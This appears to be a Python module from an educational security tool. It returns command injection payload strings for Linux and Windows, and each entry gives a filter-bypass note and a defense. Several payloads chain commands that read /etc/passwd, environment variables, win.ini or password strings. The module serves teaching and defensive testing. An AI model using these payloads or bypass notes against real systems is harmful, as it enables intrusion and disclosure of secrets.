"""
CMDi Module - Command Injection (Pattern-Based, Educational Templates)

Generates command injection PATTERN payloads for study purposes only.
- All outputs are STRINGS/TEMPLATES. No commands are executed.
- OS detection: Linux vs Windows (--os linux | windows).
- Command separators are provided as strings only.
- Includes explanations of why filters fail.

Reference: OWASP Command Injection
https://owasp.org/www-community/attacks/Command_Injection

DISCLAIMER: These payloads are disabled by default and clearly marked as
examples. For authorized testing, academic learning, and defensive research only.
"""

# Label for all CMDi payloads (templates only, do not execute)
TEMPLATE_LABEL = "[TEMPLATE - DO NOT EXECUTE]"


def _linux_separators():
    """Command separator payloads (strings only) - Linux/Unix."""
    return [
        {
            "payload": ";",
            "context": "Semicolon separator",
            "description": "Sequential command chaining in sh/bash.",
            "bypass": "Runs next command after semicolon.",
            "defense": "Block or strip ; in user input; avoid passing input to shell.",
            "filter_fail": "Filters that only block spaces or newlines often allow ;.",
        },
        {
            "payload": "|",
            "context": "Pipe separator",
            "description": "Pipe output of left command into right command.",
            "bypass": "Chains commands; useful when first command is app-controlled.",
            "defense": "Do not pass user input to shell; use APIs without shell.",
            "filter_fail": "Single-character filters may miss |; encoding can hide it.",
        },
        {
            "payload": "&&",
            "context": "AND separator",
            "description": "Run second command only if first succeeds.",
            "bypass": "Common in payloads; often allowed in 'allowed' character sets.",
            "defense": "Whitelist allowed characters; reject && and ||.",
            "filter_fail": "Keyword filters blocking ';' may still allow &&.",
        },
        {
            "payload": "||",
            "context": "OR separator",
            "description": "Run second command only if first fails.",
            "bypass": "Useful when first command fails (e.g. invalid argument).",
            "defense": "Same as AND; block all logical operators in user input.",
            "filter_fail": "Less commonly blocked than ; or newline.",
        },
        {
            "payload": "`",
            "context": "Backtick (command substitution)",
            "description": "Backticks execute enclosed command and substitute output.",
            "bypass": "e.g. `id` injects command id.",
            "defense": "Escape or reject backticks; avoid shell execution.",
            "filter_fail": "Many filters focus on spaces/semicolons and miss backticks.",
        },
        {
            "payload": "$(",
            "context": "Command substitution (POSIX)",
            "description": "Alternative form of command substitution; closes with ).",
            "bypass": "e.g. $(id) injects command id.",
            "defense": "Block $ and ( in user-controlled input to shell.",
            "filter_fail": "Regex that only matches 'dangerous' words may miss $(.).",
        },
        {
            "payload": "\n",
            "context": "Newline separator",
            "description": "Newline starts a new command in shell.",
            "bypass": "Bypasses filters that block ; but allow newline.",
            "defense": "Reject or normalize newlines in input passed to shell.",
            "filter_fail": "Filters blocking ; and | often allow \\n or %0a.",
        },
        {
            "payload": "#",
            "context": "Comment (rest of line ignored)",
            "description": "In shell, # starts a comment; can truncate app command.",
            "bypass": "e.g. legitimate_arg # && malicious.",
            "defense": "Validate full command shape; reject # in user input.",
            "filter_fail": "Comment character frequently not in blocklists.",
        },
        {
            "payload": "%0a",
            "context": "URL-encoded newline",
            "description": "Newline in URL form; splits command when decoded.",
            "bypass": "Bypasses filters that block literal newline or ;.",
            "defense": "Decode then validate; reject newlines and control chars.",
            "filter_fail": "Validation before URL decoding misses %0a.",
        },
        {
            "payload": "\t",
            "context": "Tab (IFS in some shells)",
            "description": "Tab can act as argument separator in sh/bash.",
            "bypass": "Filters blocking space sometimes allow tab.",
            "defense": "Normalize or reject all whitespace in shell input.",
            "filter_fail": "Space-only filters often ignore \\t.",
        },
        {
            "payload": "%09",
            "context": "URL-encoded tab",
            "description": "Tab in URL form; same bypass as literal tab.",
            "bypass": "Double encoding or mixed encoding evades simple checks.",
            "defense": "Decode then validate; reject control and separator chars.",
            "filter_fail": "Filters that don't decode %09 miss it.",
        },
    ]


def _windows_separators():
    """Command separator payloads (strings only) - Windows cmd.exe."""
    return [
        {
            "payload": "&",
            "context": "Ampersand separator (cmd)",
            "description": "Run next command after & in cmd.exe.",
            "bypass": "Simple chaining; often allowed in URLs or inputs.",
            "defense": "Do not pass user input to cmd.exe; use process APIs safely.",
            "filter_fail": "Filters blocking ; may not block & on Windows.",
        },
        {
            "payload": "|",
            "context": "Pipe separator",
            "description": "Pipe output between commands in cmd.",
            "bypass": "Same concept as Unix; e.g. dir | findstr passwd.",
            "defense": "Avoid shell; validate/sanitize if shell is required.",
            "filter_fail": "Single-char allowlists may include | for 'pipes'.",
        },
        {
            "payload": "&&",
            "context": "AND separator (cmd)",
            "description": "Run second command only if first succeeds.",
            "bypass": "Common in Windows one-liners.",
            "defense": "Block && and || in user input passed to shell.",
            "filter_fail": "Word-based filters often miss two-character operators.",
        },
        {
            "payload": "||",
            "context": "OR separator (cmd)",
            "description": "Run second command only if first fails.",
            "bypass": "Useful when app command fails.",
            "defense": "Same as AND.",
            "filter_fail": "Same as AND; often not in blocklist.",
        },
        {
            "payload": "%0a",
            "context": "URL-encoded newline",
            "description": "Newline in URL form; can split command in some contexts.",
            "bypass": "Bypasses filters that block literal newline or &.",
            "defense": "Decode then validate; reject control chars and newlines.",
            "filter_fail": "Filters that don't decode %0a before validation miss it.",
        },
        {
            "payload": "\n",
            "context": "Newline separator",
            "description": "Newline can start new command in cmd in some invocations.",
            "bypass": "Same as Linux; often allowed when ; and & are blocked.",
            "defense": "Normalize or reject newlines in input to shell.",
            "filter_fail": "Input validated before newline normalization fails.",
        },
        {
            "payload": "%0d%0a",
            "context": "URL-encoded CRLF",
            "description": "Carriage return + newline in URL form; line break in cmd.",
            "bypass": "Some parsers treat CRLF as command boundary.",
            "defense": "Decode then validate; reject CR, LF, CRLF.",
            "filter_fail": "Filters that don't decode %0d%0a miss it.",
        },
        {
            "payload": "^",
            "context": "Caret escape (cmd.exe)",
            "description": "Escape character in cmd; can break quoting or chain in some cases.",
            "bypass": "Rarely blocked; can alter parsing of following chars.",
            "defense": "Reject ^ in user input passed to cmd.",
            "filter_fail": "Caret often not in blocklists.",
        },
    ]


def _linux_patterns():
    """Example injection patterns (strings only) - Linux. Clearly marked as templates."""
    return [
        {
            "payload": "; ls -la",
            "context": f"{TEMPLATE_LABEL} Semicolon + command",
            "description": "List directory contents (example string only).",
            "bypass": "Works when semicolon is not filtered.",
            "defense": "Whitelist allowed commands; avoid shell execution.",
            "filter_fail": "Blacklist of 'ls' may miss ' ls -la' or encoded forms.",
        },
        {
            "payload": "| cat /etc/passwd",
            "context": f"{TEMPLATE_LABEL} Pipe + command",
            "description": "Read password file (example string only).",
            "bypass": "Chains commands with pipe.",
            "defense": "Input validation; use safer APIs; never pass input to shell.",
            "filter_fail": "Filter blocking 'cat' may allow 'cat' with spaces/encoding.",
        },
        {
            "payload": "&& whoami",
            "context": f"{TEMPLATE_LABEL} AND + command",
            "description": "Display current user (example string only).",
            "bypass": "Executes if previous command succeeds.",
            "defense": "Avoid system()/exec with shell; use parameterized execution.",
            "filter_fail": "Filters that allow '&&' for 'logic' allow injection.",
        },
        {
            "payload": "|| id",
            "context": f"{TEMPLATE_LABEL} OR + command",
            "description": "Display user/group IDs (example string only).",
            "bypass": "Executes if previous command fails.",
            "defense": "Use parameterized execution; no user input in shell.",
            "filter_fail": "OR is less commonly blocked than ; or pipe.",
        },
        {
            "payload": "`uname -a`",
            "context": f"{TEMPLATE_LABEL} Backtick substitution",
            "description": "System information (example string only).",
            "bypass": "Command substitution technique.",
            "defense": "Escape shell metacharacters; disallow backticks.",
            "filter_fail": "Many WAFs focus on ; and |, not backticks.",
        },
        {
            "payload": "$(whoami)",
            "context": f"{TEMPLATE_LABEL} POSIX substitution",
            "description": "Substitute output of whoami (example string only).",
            "bypass": "Alternative substitution syntax.",
            "defense": "Block $ ( and ) in input passed to shell.",
            "filter_fail": "Regex for 'dangerous' commands may not match $(...).",
        },
        {
            "payload": "\nid\n",
            "context": f"{TEMPLATE_LABEL} Newline injection",
            "description": "Newline-separated command (example string only).",
            "bypass": "Bypasses filters that block ; but allow newline.",
            "defense": "Reject newlines in input used in shell.",
            "filter_fail": "Input sanitized without normalizing newlines first.",
        },
        {
            "payload": "; id",
            "context": f"{TEMPLATE_LABEL} Semicolon + command",
            "description": "Display user/group IDs (example string only).",
            "bypass": "Works when semicolon is not filtered.",
            "defense": "Block ; and other separators; avoid shell.",
            "filter_fail": "Short commands like 'id' may not be in blocklist.",
        },
        {
            "payload": "; pwd",
            "context": f"{TEMPLATE_LABEL} Semicolon + command",
            "description": "Print working directory (example string only).",
            "bypass": "Reveals path; useful for path traversal.",
            "defense": "Whitelist allowed commands; no user input to shell.",
            "filter_fail": "Less common in blocklists than 'ls' or 'cat'.",
        },
        {
            "payload": "; uname -a",
            "context": f"{TEMPLATE_LABEL} Semicolon + command",
            "description": "System information (example string only).",
            "bypass": "OS/kernel disclosure when ; allowed.",
            "defense": "Avoid system()/exec with user input.",
            "filter_fail": "Keyword 'uname' may be allowed in some contexts.",
        },
        {
            "payload": "| head -1 /etc/passwd",
            "context": f"{TEMPLATE_LABEL} Pipe + command",
            "description": "First line of passwd file (example string only).",
            "bypass": "Pipe chains; 'head' sometimes not blocked.",
            "defense": "Never pass user input to shell; use safe APIs.",
            "filter_fail": "Filter for 'cat' may miss 'head'.",
        },
        {
            "payload": "$(cat /etc/passwd)",
            "context": f"{TEMPLATE_LABEL} POSIX substitution",
            "description": "Substitute file contents (example string only).",
            "bypass": "Command substitution; output inlined.",
            "defense": "Block $ ( ) in input to shell.",
            "filter_fail": "Nested syntax evades simple keyword checks.",
        },
        {
            "payload": "`id`",
            "context": f"{TEMPLATE_LABEL} Backtick substitution",
            "description": "Substitute output of id (example string only).",
            "bypass": "Minimal payload; backticks often not blocked.",
            "defense": "Escape or reject backticks.",
            "filter_fail": "Backtick rarely in default blocklists.",
        },
        {
            "payload": "; env",
            "context": f"{TEMPLATE_LABEL} Semicolon + command",
            "description": "List environment variables (example string only).",
            "bypass": "Can leak secrets in env.",
            "defense": "Principle of least privilege; no shell with user input.",
            "filter_fail": "Short command names often allowed.",
        },
        {
            "payload": "; sleep 5",
            "context": f"{TEMPLATE_LABEL} Time-based (blind) pattern",
            "description": "Delay for blind detection (example string only).",
            "bypass": "Useful when output is not reflected.",
            "defense": "Timeout and sandbox; block sleep/exec.",
            "filter_fail": "Time-based payloads evade output-based filters.",
        },
        {
            "payload": "%0a id %0a",
            "context": f"{TEMPLATE_LABEL} URL newline injection",
            "description": "Command surrounded by URL-encoded newlines (example string only).",
            "bypass": "Bypasses filters that don't decode %0a.",
            "defense": "Decode then validate; reject newlines.",
            "filter_fail": "Validation before decoding misses %0a.",
        },
        {
            "payload": "; ifconfig",
            "context": f"{TEMPLATE_LABEL} Semicolon + command",
            "description": "Network interface info (example string only).",
            "bypass": "Network disclosure when ; allowed.",
            "defense": "Restrict shell and network visibility.",
            "filter_fail": "Network commands often not in blocklist.",
        },
        {
            "payload": "| wc -l /etc/passwd",
            "context": f"{TEMPLATE_LABEL} Pipe + command",
            "description": "Line count of file (example string only).",
            "bypass": "Indirect file read via pipe.",
            "defense": "Input validation; no user input to shell.",
            "filter_fail": "Utilities like wc may not be blocked.",
        },
        {
            "payload": "\nwhoami\n",
            "context": f"{TEMPLATE_LABEL} Newline injection",
            "description": "Newline-wrapped command (example string only).",
            "bypass": "Bypasses ; and | filters.",
            "defense": "Reject newlines in shell input.",
            "filter_fail": "Newline not normalized before validation.",
        },
    ]


def _windows_patterns():
    """Example injection patterns (strings only) - Windows. Clearly marked as templates."""
    return [
        {
            "payload": "& dir",
            "context": f"{TEMPLATE_LABEL} Ampersand + command",
            "description": "List directory (example string only).",
            "bypass": "Works when ampersand is not filtered.",
            "defense": "Whitelist allowed commands; avoid cmd.exe with user input.",
            "filter_fail": "Filters built for Unix may not block &.",
        },
        {
            "payload": "| type C:\\Windows\\System32\\drivers\\etc\\hosts",
            "context": f"{TEMPLATE_LABEL} Pipe + command",
            "description": "Read hosts file (example string only).",
            "bypass": "Chains commands with pipe.",
            "defense": "Input validation; do not pass user input to cmd.",
            "filter_fail": "Blocking 'type' but allowing ' type ...' or encoding fails.",
        },
        {
            "payload": "&& whoami",
            "context": f"{TEMPLATE_LABEL} AND + command",
            "description": "Display current user (example string only).",
            "bypass": "Executes if previous command succeeds.",
            "defense": "Avoid cmd.exe; use safer APIs.",
            "filter_fail": "Same as Linux; && often allowed.",
        },
        {
            "payload": "|| hostname",
            "context": f"{TEMPLATE_LABEL} OR + command",
            "description": "Display computer name (example string only).",
            "bypass": "Executes if previous command fails.",
            "defense": "Parameterized execution; no user input in shell.",
            "filter_fail": "OR less commonly blocked.",
        },
        {
            "payload": "%0a whoami",
            "context": f"{TEMPLATE_LABEL} URL newline + command",
            "description": "Newline then command (example string only).",
            "bypass": "Bypasses filters that don't decode %0a.",
            "defense": "Decode then validate; reject newlines.",
            "filter_fail": "Validation before URL decoding misses %0a.",
        },
        {
            "payload": "& ipconfig",
            "context": f"{TEMPLATE_LABEL} Ampersand + command",
            "description": "Network configuration (example string only).",
            "bypass": "Works when & not filtered.",
            "defense": "Do not pass user input to cmd; use safe APIs.",
            "filter_fail": "ipconfig often not in blocklist.",
        },
        {
            "payload": "& set",
            "context": f"{TEMPLATE_LABEL} Ampersand + command",
            "description": "List environment variables (example string only).",
            "bypass": "Can leak env vars and secrets.",
            "defense": "Avoid cmd.exe with user-controlled input.",
            "filter_fail": "Short command 'set' frequently allowed.",
        },
        {
            "payload": "& type C:\\Windows\\win.ini",
            "context": f"{TEMPLATE_LABEL} Ampersand + command",
            "description": "Read win.ini (example string only).",
            "bypass": "File read via type.",
            "defense": "Input validation; block & and |.",
            "filter_fail": "Path with backslashes may evade path filters.",
        },
        {
            "payload": "&& tasklist",
            "context": f"{TEMPLATE_LABEL} AND + command",
            "description": "List processes (example string only).",
            "bypass": "Executes if previous command succeeds.",
            "defense": "Block && and || in user input.",
            "filter_fail": "tasklist may not be in blocklist.",
        },
        {
            "payload": "|| ping -n 1 127.0.0.1",
            "context": f"{TEMPLATE_LABEL} OR + command",
            "description": "Ping (time-based or outbound check; example string only).",
            "bypass": "Runs when first command fails.",
            "defense": "Block || and outbound access in sandbox.",
            "filter_fail": "ping often allowed for 'diagnostics'.",
        },
        {
            "payload": "%0a dir %0a",
            "context": f"{TEMPLATE_LABEL} URL newline injection",
            "description": "dir wrapped in URL newlines (example string only).",
            "bypass": "Bypasses filters that don't decode %0a.",
            "defense": "Decode then validate; reject newlines.",
            "filter_fail": "Validation before decoding misses %0a.",
        },
        {
            "payload": "& whoami /all",
            "context": f"{TEMPLATE_LABEL} Ampersand + command",
            "description": "Current user and SID (example string only).",
            "bypass": "Detailed user disclosure.",
            "defense": "No user input to cmd.",
            "filter_fail": "Whoami with switches may not be blocked.",
        },
        {
            "payload": "| findstr /i password",
            "context": f"{TEMPLATE_LABEL} Pipe + command",
            "description": "Search for string in piped output (example string only).",
            "bypass": "Filter output of previous command.",
            "defense": "Block | and dangerous commands.",
            "filter_fail": "findstr often allowed in allowlists.",
        },
        {
            "payload": "& ver",
            "context": f"{TEMPLATE_LABEL} Ampersand + command",
            "description": "Windows version (example string only).",
            "bypass": "Minimal disclosure payload.",
            "defense": "Whitelist allowed commands only.",
            "filter_fail": "Short commands rarely blocked.",
        },
        {
            "payload": "& systeminfo",
            "context": f"{TEMPLATE_LABEL} Ampersand + command",
            "description": "System information (example string only).",
            "bypass": "OS and patch level disclosure.",
            "defense": "Avoid shell with user input.",
            "filter_fail": "systeminfo may not be in blocklist.",
        },
    ]


def run(args):
    """
    Generate command injection payload TEMPLATES (pattern-based, no execution).

    Args:
        args: Command-line arguments. Uses args.os in ['linux', 'windows'].

    Returns:
        List of payload dicts (payload, context, description, bypass, defense, filter_fail).
    """
    os_type = getattr(args, "os", "linux") or "linux"
    os_type = os_type.lower()
    if os_type not in ("linux", "windows"):
        os_type = "linux"

    # Build: separators (strings only) + example patterns (clearly marked)
    if os_type == "linux":
        separators = _linux_separators()
        patterns = _linux_patterns()
    else:
        separators = _windows_separators()
        patterns = _windows_patterns()

    # Optional: add module label for exporters
    for item in separators + patterns:
        item.setdefault("module", "cmdi")
        item.setdefault("os", os_type)

    return separators + patterns
